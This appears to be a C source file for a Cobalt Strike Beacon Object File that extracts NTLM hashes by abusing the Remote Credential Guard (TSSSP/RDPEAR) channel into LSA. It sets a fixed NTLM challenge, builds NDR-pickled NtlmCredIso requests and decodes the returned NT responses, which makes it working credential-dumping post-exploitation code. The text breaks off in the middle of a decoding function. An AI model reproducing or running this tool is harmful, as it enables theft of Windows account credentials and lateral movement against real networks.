//dgb_ntlm_extract.c ntlm hash extraction via tsremoteguard


#include "beacon.h"
#include "dgb_ntlm_extract.h"
#include "dgb_api.h"
#include "dgb_tssspasn1.h"
#include "dgb_crypto.h"

//rdpear magic constant
#define RDPEAR_MAGIC 0x4eacc3c8

//per-run challenge (set from go(); default is the classic 1122334455667788)
static uint8_t g_ntChallenge[8] = { 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88 };

//per-run crediso sequence (mirrored back in the lsa response)
static uint16_t g_wrapSeq = 0;

void DgbNtlmSetChallenge(const uint8_t* chal8)
{
    if (chal8) MSVCRT$memcpy(g_ntChallenge, chal8, 8);
}

const uint8_t* DgbNtlmGetChallenge(void)
{
    return g_ntChallenge;
}

void DgbNtlmSetCredIsoSeq(uint16_t seq)
{
    g_wrapSeq = seq;
}

uint16_t DgbNtlmGetCredIsoSeq(void)
{
    return g_wrapSeq;
}


// ============================================================
//rpcrt4 message-pickling engine for the ntlmv2 (0x202) call.
//the reference tool does not hand-roll NDR for this call - it pickles via
//rpcrt4's Mes*/NdrMesType*3 APIs using the MIDL-generated format strings.
//the tables below are lifted VERBATIM from the generated stub
//(DumpGuard/DumpGuard/rcg_NtlmCredIsoRemote_c.c, MIDL 8.01 output).
// ============================================================

//rcg_NtlmCredIsoRemote__MIDL_TypeFormatString.Format (523 bytes, verified
//against every offset annotation in the stub comments)
static const unsigned char dgb_ntlm_tfs[523] = {
    0x00,0x00,0x12,0x01,0x4e,0x01,0x2b,0x0d,0x06,0x00,0xf8,0xff,
    0x01,0x00,0x02,0x00,0x28,0x00,0x06,0x00,0x00,0x02,0x00,0x00,
    0x22,0x00,0x01,0x02,0x00,0x00,0x60,0x00,0x02,0x02,0x00,0x00,
    0xb6,0x00,0x03,0x02,0x00,0x00,0xdc,0x00,0x04,0x02,0x00,0x00,
    0xfa,0x00,0x05,0x02,0x00,0x00,0x08,0x01,0xff,0xff,0x15,0x03,
    0x04,0x00,0x08,0x5b,0x1d,0x00,0x14,0x00,0x01,0x5b,0x15,0x00,
    0x14,0x00,0x4c,0x00,0xf4,0xff,0x5c,0x5b,0x1d,0x00,0x10,0x00,
    0x01,0x5b,0x15,0x00,0x10,0x00,0x4c,0x00,0xf4,0xff,0x5c,0x5b,
    0x1a,0x01,0x50,0x00,0x00,0x00,0x00,0x00,0x02,0x02,0x02,0x3d,
    0x0d,0x4c,0x00,0xd7,0xff,0x4c,0x00,0xe3,0xff,0x4c,0x00,0xdf,
    0xff,0x4c,0x00,0xcb,0xff,0x5b,0x1a,0x03,0x08,0x00,0x00,0x00,
    0x04,0x00,0x36,0x5b,0x12,0x00,0xd6,0xff,0x1d,0x00,0x08,0x00,
    0x01,0x5b,0x1b,0x00,0x01,0x00,0x19,0x00,0x1c,0x00,0x01,0x00,
    0x02,0x5b,0x1a,0x03,0x28,0x00,0x00,0x00,0x0e,0x00,0x02,0x02,
    0x02,0x3d,0x0d,0x4c,0x00,0x99,0xff,0x08,0x36,0x5b,0x12,0x20,
    0xde,0xff,0x1c,0x01,0x02,0x00,0x17,0x55,0x02,0x00,0x01,0x00,
    0x17,0x55,0x00,0x00,0x01,0x00,0x05,0x5b,0x1a,0x03,0x10,0x00,
    0x00,0x00,0x08,0x00,0x06,0x06,0x40,0x36,0x5c,0x5b,0x12,0x20,
    0xde,0xff,0x1a,0x03,0x28,0x00,0x00,0x00,0x0c,0x00,0x36,0x36,
    0x36,0x36,0x4c,0x00,0xa4,0xff,0x5c,0x5b,0x12,0x00,0xb0,0xff,
    0x12,0x00,0xd6,0xff,0x12,0x00,0xd2,0xff,0x12,0x00,0xce,0xff,
    0x15,0x00,0x08,0x00,0x4c,0x00,0x8a,0xff,0x5c,0x5b,0x1a,0x03,
    0x10,0x00,0x00,0x00,0x06,0x00,0x36,0x36,0x5c,0x5b,0x12,0x00,
    0xe8,0xff,0x12,0x00,0x86,0xff,0x1d,0x00,0x18,0x00,0x01,0x5b,
    0x15,0x00,0x18,0x00,0x4c,0x00,0xf4,0xff,0x5c,0x5b,0x1a,0x03,
    0x10,0x00,0x00,0x00,0x06,0x00,0x36,0x36,0x5c,0x5b,0x12,0x00,
    0xe8,0xff,0x12,0x00,0x62,0xff,0x1a,0x03,0x10,0x00,0x00,0x00,
    0x06,0x00,0x36,0x36,0x5c,0x5b,0x12,0x00,0x52,0xff,0x12,0x00,
    0x4e,0xff,0x1a,0x03,0x30,0x00,0x00,0x00,0x00,0x00,0x0d,0x40,
    0x4c,0x00,0xa8,0xfe,0x5c,0x5b,0x12,0x01,0x96,0x00,0x2b,0x0d,
    0x06,0x00,0xf8,0xff,0x01,0x00,0x02,0x00,0x40,0x00,0x06,0x00,
    0x00,0x02,0x00,0x00,0xc2,0xfe,0x01,0x02,0x00,0x00,0x1c,0x00,
    0x02,0x02,0x00,0x00,0x3e,0x00,0x03,0x02,0x00,0x00,0x54,0x00,
    0x04,0x02,0x00,0x00,0x58,0x00,0x05,0x02,0x00,0x00,0x5c,0x00,
    0xff,0xff,0x1a,0x03,0x28,0x00,0x00,0x00,0x00,0x00,0x4c,0x00,
    0xfa,0xfe,0x5c,0x5b,0x15,0x00,0x18,0x00,0x4c,0x00,0xa2,0xfe,
    0x4c,0x00,0xda,0xfe,0x5c,0x5b,0x1b,0x00,0x01,0x00,0x17,0x00,
    0x00,0x00,0x01,0x00,0x02,0x5b,0x1a,0x03,0x40,0x00,0x00,0x00,
    0x12,0x00,0x06,0x42,0x36,0x4c,0x00,0xd9,0xff,0x4c,0x00,0x83,
    0xfe,0x4c,0x00,0x25,0xff,0x5b,0x12,0x20,0xda,0xff,0x15,0x00,
    0x18,0x00,0x4c,0x00,0x3c,0xff,0x5c,0x5b,0x15,0x00,0x10,0x00,
    0x4c,0x00,0x68,0xfe,0x5c,0x5b,0x15,0x03,0x0c,0x00,0x08,0x08,
    0x08,0x5b,0x1a,0x03,0x48,0x00,0x00,0x00,0x00,0x00,0x0d,0x08,
    0x4c,0x00,0x60,0xff,0x5c,0x5b,0x00
};

//ProcFormatString (empty in the stub) + FormatStringOffsetTable ({0})
static const unsigned char dgb_ntlm_pfs[1] = { 0x00 };
static const unsigned short dgb_ntlm_fsot[1] = { 0 };

//DCE_TypePicklingOffsets: [0]=PNtlmCredIsoRemoteInput (fmt offset 2),
//[1]=PNtlmCredIsoRemoteOutput (fmt offset 354)
static const unsigned long dgb_ntlm_dce_offsets[2] = { 2, 354 };
static const unsigned long* dgb_ntlm_type_offsets[2] = { dgb_ntlm_dce_offsets, NULL };

//__MIDL_TypePicklingInfo from the stub
static const MIDL_TYPE_PICKLING_INFO dgb_ntlm_pickling_info = {
    0x33205054,   //signature & version: TP 1
    0x3,          //flags: Oicf NewCorrDesc
    { 0, 0, 0 }
};

//_RpcTransferSyntax_2_0 (static const in the stub - no rpcrt4 data export needed)
static const RPC_SYNTAX_IDENTIFIER dgb_ntlm_transfer_syntax =
    {{0x8A885D04,0x1CEB,0x11C9,{0x9F,0xE8,0x08,0x00,0x2B,0x10,0x48,0x60}},{2,0}};

//user alloc/free for the engine (stub uses MIDL_user_allocate/free)
static void* __RPC_API dgb_midl_user_allocate(size_t size) { return LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT, size); }
static void __RPC_API dgb_midl_user_free(void* p) { LocalFree(p); }

static handle_t dgb_ntlm_auto_handle = NULL;

static MIDL_SYNTAX_INFO dgb_ntlm_syntax_info[1];
static MIDL_STUB_DESC dgb_ntlm_stub_desc;
static MIDL_STUBLESS_PROXY_INFO dgb_ntlm_proxy_info;
static RPC_CLIENT_INTERFACE dgb_ntlm_rpc_client_if;
static BOOL dgb_ntlm_stub_inited = FALSE;

//NDR 2.0 syntax info only (deliberate deviation from the stub's two-entry
//table: we create NDR-2.0 pickling handles, so the NDR64 syntax info and its
//__midl_frag tables are never consulted)
static void dgb_ntlm_stub_init_once(void)
{
    if (dgb_ntlm_stub_inited) return;

    MSVCRT$memset(&dgb_ntlm_rpc_client_if, 0, sizeof(dgb_ntlm_rpc_client_if));
    dgb_ntlm_rpc_client_if.Length = sizeof(RPC_CLIENT_INTERFACE);
    //InterfaceId: 2cb7a1ea-8fe2-47ef-afb9-fa78216b4e44 v1.0
    {
        unsigned char iidBytes[16] = { 0xea,0xa1,0xb7,0x2c, 0xe2,0x8f, 0xef,0x47, 0xaf,0xb9, 0xfa,0x78,0x21,0x6b,0x4e,0x44 };
        MSVCRT$memcpy(&dgb_ntlm_rpc_client_if.InterfaceId.SyntaxGUID, iidBytes, 16);
        dgb_ntlm_rpc_client_if.InterfaceId.SyntaxVersion.MajorVersion = 1;
        dgb_ntlm_rpc_client_if.InterfaceId.SyntaxVersion.MinorVersion = 0;
    }
    dgb_ntlm_rpc_client_if.TransferSyntax = dgb_ntlm_transfer_syntax;
    dgb_ntlm_rpc_client_if.InterpreterInfo = &dgb_ntlm_proxy_info;
    dgb_ntlm_rpc_client_if.Flags = 0x02000000;

    MSVCRT$memset(&dgb_ntlm_stub_desc, 0, sizeof(dgb_ntlm_stub_desc));
    dgb_ntlm_stub_desc.RpcInterfaceInformation = &dgb_ntlm_rpc_client_if;
    dgb_ntlm_stub_desc.pfnAllocate = dgb_midl_user_allocate;
    dgb_ntlm_stub_desc.pfnFree = dgb_midl_user_free;
    dgb_ntlm_stub_desc.IMPLICIT_HANDLE_INFO.pAutoHandle = &dgb_ntlm_auto_handle;
    dgb_ntlm_stub_desc.pFormatTypes = dgb_ntlm_tfs;
    dgb_ntlm_stub_desc.fCheckBounds = 1;
    dgb_ntlm_stub_desc.Version = 0x60001;
    dgb_ntlm_stub_desc.MIDLVersion = 0x8010274;
    dgb_ntlm_stub_desc.mFlags = 0x2000001;
    dgb_ntlm_stub_desc.ProxyServerInfo = &dgb_ntlm_proxy_info;

    MSVCRT$memset(dgb_ntlm_syntax_info, 0, sizeof(dgb_ntlm_syntax_info));
    dgb_ntlm_syntax_info[0].TransferSyntax = dgb_ntlm_transfer_syntax;
    dgb_ntlm_syntax_info[0].ProcString = dgb_ntlm_pfs;
    dgb_ntlm_syntax_info[0].FmtStringOffset = dgb_ntlm_fsot;
    dgb_ntlm_syntax_info[0].TypeString = dgb_ntlm_tfs;

    MSVCRT$memset(&dgb_ntlm_proxy_info, 0, sizeof(dgb_ntlm_proxy_info));
    dgb_ntlm_proxy_info.pStubDesc = &dgb_ntlm_stub_desc;
    dgb_ntlm_proxy_info.ProcFormatString = dgb_ntlm_pfs;
    dgb_ntlm_proxy_info.FormatStringOffset = dgb_ntlm_fsot;
    dgb_ntlm_proxy_info.pTransferSyntax = (PRPC_SYNTAX_IDENTIFIER)&dgb_ntlm_transfer_syntax;
    dgb_ntlm_proxy_info.nCount = 1;
    dgb_ntlm_proxy_info.pSyntaxInfo = dgb_ntlm_syntax_info;

    dgb_ntlm_stub_inited = TRUE;
}

//managed (unmanaged-memory) layouts per the IDL, used by the engine.
//sizes verified against the MIDL format strings: input struct 48,
//output struct 72, IUM_UNICODE_STRING 16
#pragma pack(push, 8)
typedef struct _DG_NTLM_MES_INPUT {
    int32_t CallId;   //RemoteGuardCallId enum (4 bytes in memory)
    MSV1_0_REMOTE_ENCRYPTED_SECRETS* Credential;
    DGB_IUM_UNICODE_STRING* UserName;
    DGB_IUM_UNICODE_STRING* LogonDomainName;
    DGB_IUM_UNICODE_STRING* ServerName;
    uint8_t ChallengeToClient[8];
} DGB_NTLM_MES_INPUT;

typedef struct _DG_NTLM_MES_LM3_RESPONSE {
    uint8_t Response[16];
    uint8_t ChallengeFromClient[8];
} DGB_NTLM_MES_LM3_RESPONSE;

typedef struct _DG_NTLM_MES_OUTPUT {
    int32_t CallId;
    int32_t Status;
    uint16_t Ntlm3ResponseLength;
    char* Ntlm3Response;
    DGB_NTLM_MES_LM3_RESPONSE Lm3Response;
    uint8_t UserSessionKey[16];
    uint8_t LmSessionKey[8];
} DGB_NTLM_MES_OUTPUT;
#pragma pack(pop)


//helper to build rdpear header

static RDPEAR_PAYLOAD_HEADER BuildRdpearHeader(uint32_t bodyLen, ULONG_PTR ctxHighPart)
{
    RDPEAR_PAYLOAD_HEADER h;
    h.ProtocolMagic = RDPEAR_MAGIC;
    h.Length = bodyLen;
    h.Version = 0;
    h.Reserved = 0;
    h.TsPkgContext = ctxHighPart;
    return h;
}


//layer 4: lsa tsssp package call

BOOL DgbNtlmCallPackageLayer4(
    const DGB_BUFFER* input,
    DGB_BUFFER* output)
{
    DGB_DBG("[DGB] layer-4: begin, inputLen=%u", input ? input->length : 0);
    DgbBufClear(output);

    //connect to LSA
    HANDLE LsaHandle = NULL;
    NTSTATUS status = DgbLsaConnectUntrusted(&LsaHandle);
    DGB_DBG("[DGB] layer-4: LsaConnectUntrusted returned 0x%08X, handle=0x%p",
        (unsigned)status, LsaHandle);
    if (status < 0 || !LsaHandle) {
        DGB_ERR( "[DGB] layer-4: LsaConnectUntrusted unsuccessful");
        return FALSE;
    }

    //lookup TSSSP package
    LSA_STRING PackageName;
    PackageName.Buffer = (PCHAR)"TSSSP";
    PackageName.Length = 5;
    PackageName.MaximumLength = 5;

    ULONG AuthenticationPackage = 0;
    status = DgbLsaLookupAuthenticationPackage(LsaHandle, &PackageName, &AuthenticationPackage);
    DGB_DBG("[DGB] layer-4: LsaLookupAuthPkg returned 0x%08X, pkgId=%u",
        (unsigned)status, AuthenticationPackage);
    if (status < 0) {
        DGB_ERR( "[DGB] layer-4: LsaLookupAuthPkg unsuccessful");
        DgbLsaDeregisterLogonProcess(LsaHandle);
        return FALSE;
    }

    //call the package
    PVOID ReturnBuffer = NULL;
    ULONG ReturnBufferSize = 0;
    NTSTATUS ProtocolStatus = 0;

    DGB_DBG("[DGB] layer-4: calling LsaCallAuthPkg, inputLen=%u", input->length);
    status = DgbLsaCallAuthenticationPackage(
        LsaHandle,
        AuthenticationPackage,
        (PVOID)input->data,
        (ULONG)input->length,
        &ReturnBuffer,
        &ReturnBufferSize,
        &ProtocolStatus);

    DGB_DBG("[DGB] layer-4: LsaCallAuthPkg returned status=0x%08X protoStatus=0x%08X retBufSize=%u retBuf=0x%p",
        (unsigned)status, (unsigned)ProtocolStatus, ReturnBufferSize, ReturnBuffer);

    BOOL ok = FALSE;
    if (status >= 0 && ReturnBuffer && ReturnBufferSize > 0) {
        DgbBufInit(output, ReturnBufferSize);
        DgbBufAppend(output, (uint8_t*)ReturnBuffer, ReturnBufferSize);
        ok = TRUE;
        DGB_DBG("[DGB] layer-4: success, output len=%u", output->length);
        DgbLsaFreeReturnBuffer(ReturnBuffer);
    } else {
        DGB_ERR( "[DGB] layer-4: LsaCallAuthPkg unsuccessful or returned no data");
    }

    DgbLsaDeregisterLogonProcess(LsaHandle);
    return ok;
}


//layer 3: rdpear wrapper

BOOL DgbNtlmCallPackageLayer3(
    const DGB_BUFFER* body,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* output)
{
    DGB_DBG("[DGB] layer-3: begin bodyLen=%u ctxHigh=0x%p",
        body ? body->length : 0, (void*)tssspCtxHigh);
    DgbBufClear(output);

    //build RDPEAR header
    RDPEAR_PAYLOAD_HEADER hdr = BuildRdpearHeader(body->length, tssspCtxHigh);
    DGB_DBG("[DGB] layer-3: RDPEAR hdr built");

    //build payload: header + body
    DGB_BUFFER payload = {0};
    DgbBufInit(&payload, sizeof(hdr) + body->length);
    DgbBufAppend(&payload, (uint8_t*)&hdr, sizeof(hdr));
    DgbBufAppend(&payload, body->data, body->length);
    DGB_DBG("[DGB] layer-3: payload len=%u", payload.length);

    //call Layer 4
    DGB_BUFFER response = {0};
    if (!DgbNtlmCallPackageLayer4(&payload, &response)) {
        DGB_ERR( "[DGB] layer-3: layer-4 unsuccessful");
        DgbBufFree(&payload);
        return FALSE;
    }
    DgbBufFree(&payload);
    DGB_DBG("[DGB] layer-3: layer-4 replied, respLen=%u", response.length);

    //validate response header
    if (response.length < sizeof(RDPEAR_PAYLOAD_HEADER)) {
        DGB_ERR( "[DGB] layer-3: response undersized (%u < %u)",
            response.length, (uint32_t)sizeof(RDPEAR_PAYLOAD_HEADER));
        DgbBufFree(&response);
        return FALSE;
    }

    RDPEAR_PAYLOAD_HEADER* respHdr = (RDPEAR_PAYLOAD_HEADER*)response.data;
    if (respHdr->ProtocolMagic != RDPEAR_MAGIC) {
        DGB_ERR( "[DGB] layer-3: unexpected magic 0x%08X (wanted 0x%08X)",
            respHdr->ProtocolMagic, RDPEAR_MAGIC);
        DgbBufFree(&response);
        return FALSE;
    }

    if (respHdr->Length > response.length - sizeof(RDPEAR_PAYLOAD_HEADER)) {
        DGB_ERR( "[DGB] layer-3: respHdr->Length too big (%u > %u)",
            respHdr->Length, response.length - (uint32_t)sizeof(RDPEAR_PAYLOAD_HEADER));
        DgbBufFree(&response);
        return FALSE;
    }
    DGB_DBG("[DGB] layer-3: RDPEAR response OK, bodyLen=%u", respHdr->Length);

    //extract body from response
    DgbBufInit(output, respHdr->Length);
    DgbBufAppend(output, response.data + sizeof(RDPEAR_PAYLOAD_HEADER), respHdr->Length);

    DgbBufFree(&response);
    return TRUE;
}


//layer 2: tsremoteguardinnerpacket + sealing. packageName selects the LSA
//package that handles the CredIso request (L"NTLM" / L"Kerberos"; the
//reference passes it per call - tsssp_rdpear_send_kerb_request uses
//L"Kerberos")

BOOL DgbCallPackageLayer2(
    const DGB_BUFFER* input,
    const wchar_t* packageName,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* output)
{
    DGB_DBG("[DGB] layer-2: begin, inputLen=%u", input ? input->length : 0);
    DgbBufClear(output);

    //build TSRemoteGuardInnerPacket
    TSRemoteGuardInnerPacket packet;
    MSVCRT$memset(&packet, 0, sizeof(packet));
    packet.Flags = TSREMOTEGUARDINNERPACKET_HAS_VERSION;  //has version
    packet.Version = TsRemoteGuardv1;

    uint32_t nameChars = 0;
    while (packageName && packageName[nameChars]) nameChars++;
    if (!nameChars) {
        DGB_ERR( "[DGB] layer-2: package name is empty");
        return FALSE;
    }
    packet.PackageName.value = (uint8_t*)packageName;
    packet.PackageName.length = nameChars * sizeof(wchar_t);

    packet.Buffer.value = input->data;
    packet.Buffer.length = input->length;

    //encode inner packet
    DGB_BUFFER innerEncoded = {0};
    if (!DgbTsEncodeRemoteGuardInnerPacket(&packet, &innerEncoded)) {
        DGB_ERR( "[DGB] layer-2: DgbTsEncodeRemoteGuardInnerPacket unsuccessful");
        return FALSE;
    }
    DGB_DBG("[DGB] layer-2: innerEncoded len=%u", innerEncoded.length);

    //seal using CredSSP context
    DGB_BUFFER sealed = {0};
    if (!DgbCredsspWrap(&innerEncoded, &sealed)) {
        DGB_ERR( "[DGB] layer-2: DgbCredsspWrap unsuccessful");
        DgbBufFree(&innerEncoded);
        return FALSE;
    }
    DgbBufFree(&innerEncoded);
    DGB_DBG("[DGB] layer-2: sealed len=%u", sealed.length);

    //call Layer 3
    DGB_BUFFER l3Out = {0};
    if (!DgbNtlmCallPackageLayer3(&sealed, tssspCtxHigh, &l3Out)) {
        DGB_ERR( "[DGB] layer-2: layer-3 unsuccessful");
        DgbBufFree(&sealed);
        return FALSE;
    }
    DgbBufFree(&sealed);
    DGB_DBG("[DGB] layer-2: layer-3 replied, outLen=%u", l3Out.length);

    //unseal response
    DGB_BUFFER innerPlain = {0};
    if (!DgbCredsspUnwrap(&l3Out, &innerPlain)) {
        DGB_ERR( "[DGB] layer-2: DgbCredsspUnwrap unsuccessful");
        DgbBufFree(&l3Out);
        return FALSE;
    }
    DgbBufFree(&l3Out);
    DGB_DBG("[DGB] layer-2: unwrapped, plainLen=%u", innerPlain.length);

    //decode TSRemoteGuardInnerPacket
    TSRemoteGuardInnerPacket* pInner = NULL;
    if (!DgbTsDecodeRemoteGuardInnerPacket(innerPlain.data, innerPlain.length, &pInner) || !pInner) {
        DgbBufFree(&innerPlain);
        return FALSE;
    }

    //extract buffer from inner packet
    DgbBufInit(output, pInner->Buffer.length);
    DgbBufAppend(output, pInner->Buffer.value, pInner->Buffer.length);

    DgbTsFreeRemoteGuardInnerPacket(pInner);
    DgbBufFree(&innerPlain);

    return TRUE;
}

//ntlm package variant (unchanged semantics for the v1/v2 NTLM paths)

BOOL DgbNtlmCallPackageLayer2(
    const DGB_BUFFER* input,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* output)
{
    static const wchar_t PKGNAME_NTLM_W[] = L"NTLM";
    return DgbCallPackageLayer2(input, PKGNAME_NTLM_W, tssspCtxHigh, output);
}


//ntlm ndr encoding

static void NdrWrite8(DGB_BUFFER* buf, uint8_t v) {
    DgbBufAppendByte(buf, v);
}

static void NdrWrite16(DGB_BUFFER* buf, uint16_t v) {
    DgbBufAppendByte(buf, (uint8_t)(v & 0xFF));
    DgbBufAppendByte(buf, (uint8_t)((v >> 8) & 0xFF));
}

static void NdrWrite32(DGB_BUFFER* buf, uint32_t v) {
    DgbBufAppendByte(buf, (uint8_t)(v & 0xFF));
    DgbBufAppendByte(buf, (uint8_t)((v >> 8) & 0xFF));
    DgbBufAppendByte(buf, (uint8_t)((v >> 16) & 0xFF));
    DgbBufAppendByte(buf, (uint8_t)((v >> 24) & 0xFF));
}

static void NdrAlignAbs(DGB_BUFFER* buf, uint32_t boundary) {
    while (buf->length % boundary != 0) {
        DgbBufAppendByte(buf, 0);
    }
}

BOOL DgbNtlmEncodeInput(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    DGB_BUFFER* encoded)
{
    DgbBufClear(encoded);

    if (!input || !input->NtChallenge || !input->Credential) {
        return FALSE;
    }

    NT_CHALLENGE* challenge = input->NtChallenge;
    MSV1_0_REMOTE_ENCRYPTED_SECRETS* cred = input->Credential;
    uint32_t referentCounter = 0x00020000;  //mIDL-style starting referent ID

    //initialize buffer with space for 16-byte header
    DgbBufInit(encoded, 256);

    //reserve 16 bytes for headers (will fill in later)
    uint32_t i;
    for (i = 0; i < 16; i++) {
        DgbBufAppendByte(encoded, 0);
    }

    uint32_t objectStart = encoded->length;

    //Object buffer starts at offset 16

    //top-level referent pointer ID
    uint32_t topLevelRef = referentCounter;
    referentCounter += 4;
    NdrWrite32(encoded, topLevelRef);

    //ntlmCredIsoRemoteInput structure:
    //CallId (2 bytes) - FC_ENUM16 discriminant
    NdrWrite16(encoded, (uint16_t)input->CallId);
    //Union discriminant repeated (2 bytes)
    NdrWrite16(encoded, (uint16_t)input->CallId);

    //Union arm for CalculateNtResponse:
    //NT_CHALLENGE* pointer (referent ID)
    uint32_t chalRef = referentCounter;
    referentCounter += 4;
    NdrWrite32(encoded, chalRef);

    //MSV1_0_REMOTE_ENCRYPTED_SECRETS* pointer (referent ID)
    uint32_t credRef = referentCounter;
    referentCounter += 4;
    NdrWrite32(encoded, credRef);

    //Deferred pointer data for NT_CHALLENGE (8 bytes fixed)
    DgbBufAppend(encoded, challenge->Data, 8);

    //Deferred pointer data for MSV1_0_REMOTE_ENCRYPTED_SECRETS
    //layout: FC_CHAR x3, FC_STRUCTPAD1, FC_ENUM16, FC_EMBEDDED_COMPLEX(20), padding, FC_LONG, FC_POINTER
    NdrWrite8(encoded, cred->NtPasswordPresent);
    NdrWrite8(encoded, cred->LmPasswordPresent);
    NdrWrite8(encoded, cred->ShaPasswordPresent);
    NdrWrite8(encoded, 0);  //fC_STRUCTPAD1 - padding after 3 chars

    //fC_ENUM16 - CredentialKeyType marshaled as 16-bit
    NdrWrite16(encoded, (uint16_t)cred->CredentialKeyType);
    //fC_EMBEDDED_COMPLEX - 20-byte CredentialKeySecret
    DgbBufAppend(encoded, cred->CredentialKeySecret, 20);
    //padding to align FC_LONG (EncryptedSize) to 4-byte boundary
    NdrWrite16(encoded, 0);
    //fC_LONG - EncryptedSize
    NdrWrite32(encoded, (uint32_t)cred->EncryptedSize);

    //pointer to EncryptedSecrets (4 bytes in NDR)
    uint32_t encSecretsRef = 0;
    if (cred->EncryptedSecrets && cred->EncryptedSize > 0) {
        encSecretsRef = referentCounter;
        referentCounter += 4;
    }
    NdrWrite32(encoded, encSecretsRef);

    if (encSecretsRef && cred->EncryptedSecrets && cred->EncryptedSize > 0) {
        //conformant array: max count (4 bytes) + data
        NdrWrite32(encoded, (uint32_t)cred->EncryptedSize);
        DgbBufAppend(encoded, (uint8_t*)cred->EncryptedSecrets, cred->EncryptedSize);
    }

    //align to 8-byte boundary (trailing padding)
    NdrAlignAbs(encoded, 8);

    //calculate object buffer length
    uint32_t objectLen = encoded->length - objectStart;

    //fill in headers
    //common header (8 bytes) - NDR type serialization version 1
    encoded->data[0] = 0x01;       //version = 1 (NDR)
    encoded->data[1] = 0x10;       //endianness = little-endian
    encoded->data[2] = 0x08;       //commonHeaderLength = 8 (low byte)
    encoded->data[3] = 0x00;       //commonHeaderLength (high byte)
    encoded->data[4] = 0xCC;       //filler
    encoded->data[5] = 0xCC;
    encoded->data[6] = 0xCC;
    encoded->data[7] = 0xCC;

    //private header (8 bytes)
    encoded->data[8]  = (uint8_t)(objectLen & 0xFF);
    encoded->data[9]  = (uint8_t)((objectLen >> 8) & 0xFF);
    encoded->data[10] = (uint8_t)((objectLen >> 16) & 0xFF);
    encoded->data[11] = (uint8_t)((objectLen >> 24) & 0xFF);
    encoded->data[12] = 0x00;      //filler
    encoded->data[13] = 0x00;
    encoded->data[14] = 0x00;
    encoded->data[15] = 0x00;

    return TRUE;
}


//ntlm ndr decoding - midl type pickling format

BOOL DgbNtlmDecodeOutput(
    const DGB_BUFFER* data,
    NTLM_CALC_NT_RESPONSE_OUTPUT* output)
{
    MSVCRT$memset(output, 0, sizeof(*output));

    if (!data || data->length < 16) {
        DGB_ERR( "[DGB] ndr-decode: data undersized for the header (%u)",
            data ? data->length : 0);
        return FALSE;
    }

    const uint8_t* buf = data->data;

    //debug: show header bytes
    DGB_DBG("[DGB] ndr hdr[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        buf[0], buf[1], buf[2], buf[3], buf[4], buf[5], buf[6], buf[7],
        buf[8], buf[9], buf[10], buf[11], buf[12], buf[13], buf[14], buf[15]);

    //verify common header - accept both version 1 and 2
    uint8_t version = buf[0];
    uint8_t endian = buf[1];
    if ((version != 0x01 && version != 0x02) || endian != 0x10) {
        DGB_ERR( "[DGB] ndr-decode: bad header Version=0x%02X Endian=0x%02X",
            version, endian);
        return FALSE;
    }

    //get object buffer length from private header
    uint32_t objLen = *(const uint32_t*)(buf + 8);
    DGB_DBG("[DGB] ndr: version=%u objLen=%u totalLen=%u",
        version, objLen, data->length);

    if (16 + objLen > data->length) {
        DGB_ERR( "[DGB] ndr-decode: object length mismatch (%u + %u > %u)",
            16, objLen, data->length);
        return FALSE;
    }

    const uint8_t* obj = buf + 16;

    //debug: show first 32 bytes of object buffer
    if (objLen >= 32) {
        DGB_DBG("[DGB] ndr obj[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            obj[0], obj[1], obj[2], obj[3], obj[4], obj[5], obj[6], obj[7],
            obj[8], obj[9], obj[10], obj[11], obj[12], obj[13], obj[14], obj[15]);
        DGB_DBG("[DGB] ndr obj[16:32]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            obj[16], obj[17], obj[18], obj[19], obj[20], obj[21], obj[22], obj[23],
            obj[24], obj[25], obj[26], obj[27], obj[28], obj[29], obj[30], obj[31]);
    }

    uint32_t pos = 0;

    //skip top-level pointer referent ID
    //4 bytes for NDR (version 1), 8 bytes for NDR64 (version 2)
    uint32_t refSize = (version == 0x01) ? 4 : 8;
    pos += refSize;
    DGB_DBG("[DGB] ndr: refSize=%u pos after ref=%u", refSize, pos);

    //read CallId (discriminant) - 4 bytes
    if (pos + 4 > objLen) {
        DGB_ERR( "[DGB] ndr-decode: buffer undersized for CallId");
        return FALSE;
    }
    output->CallId = *(const uint32_t*)(obj + pos);
    pos += 4;
    DGB_DBG("[DGB] ndr: CallId=0x%X pos=%u", output->CallId, pos);

    //read Status - 4 bytes
    if (pos + 4 > objLen) {
        DGB_ERR( "[DGB] ndr-decode: buffer undersized for Status");
        return FALSE;
    }
    output->Status = *(const int32_t*)(obj + pos);
    pos += 4;
    DGB_DBG("[DGB] ndr: Status=0x%X pos=%u", output->Status, pos);

    //skip union arm selector (2 bytes) - the discriminant is repeated before union data
    pos += 2;
    DGB_DBG("[DGB] ndr: skipped union selector, pos=%u", pos);

    //read NT_RESPONSE (24 bytes) - union arm data
    DGB_DBG("[DGB] ndr: reading NtResponse at pos=%u", pos);
    if (pos + 24 <= objLen) {
        MSVCRT$memcpy(output->NtResponse.Data, obj + pos, 24);
    } else {
        uint32_t avail = (objLen > pos) ? (objLen - pos) : 0;
        if (avail > 0) {
            MSVCRT$memcpy(output->NtResponse.Data, obj + pos, avail);
        }
        DGB_DBG("[DGB] ndr-decode: NtResponse only partially read (%u bytes)", avail);
    }

    //debug: show extracted NtResponse bytes
    DGB_DBG("[DGB] ndr NtResp=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        output->NtResponse.Data[0], output->NtResponse.Data[1], output->NtResponse.Data[2],
        output->NtResponse.Data[3], output->NtResponse.Data[4], output->NtResponse.Data[5],
        output->NtResponse.Data[6], output->NtResponse.Data[7], output->NtResponse.Data[8],
        output->NtResponse.Data[9], output->NtResponse.Data[10], output->NtResponse.Data[11]);
    DGB_DBG("[DGB] ndr NtResp2=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        output->NtResponse.Data[12], output->NtResponse.Data[13], output->NtResponse.Data[14],
        output->NtResponse.Data[15], output->NtResponse.Data[16], output->NtResponse.Data[17],
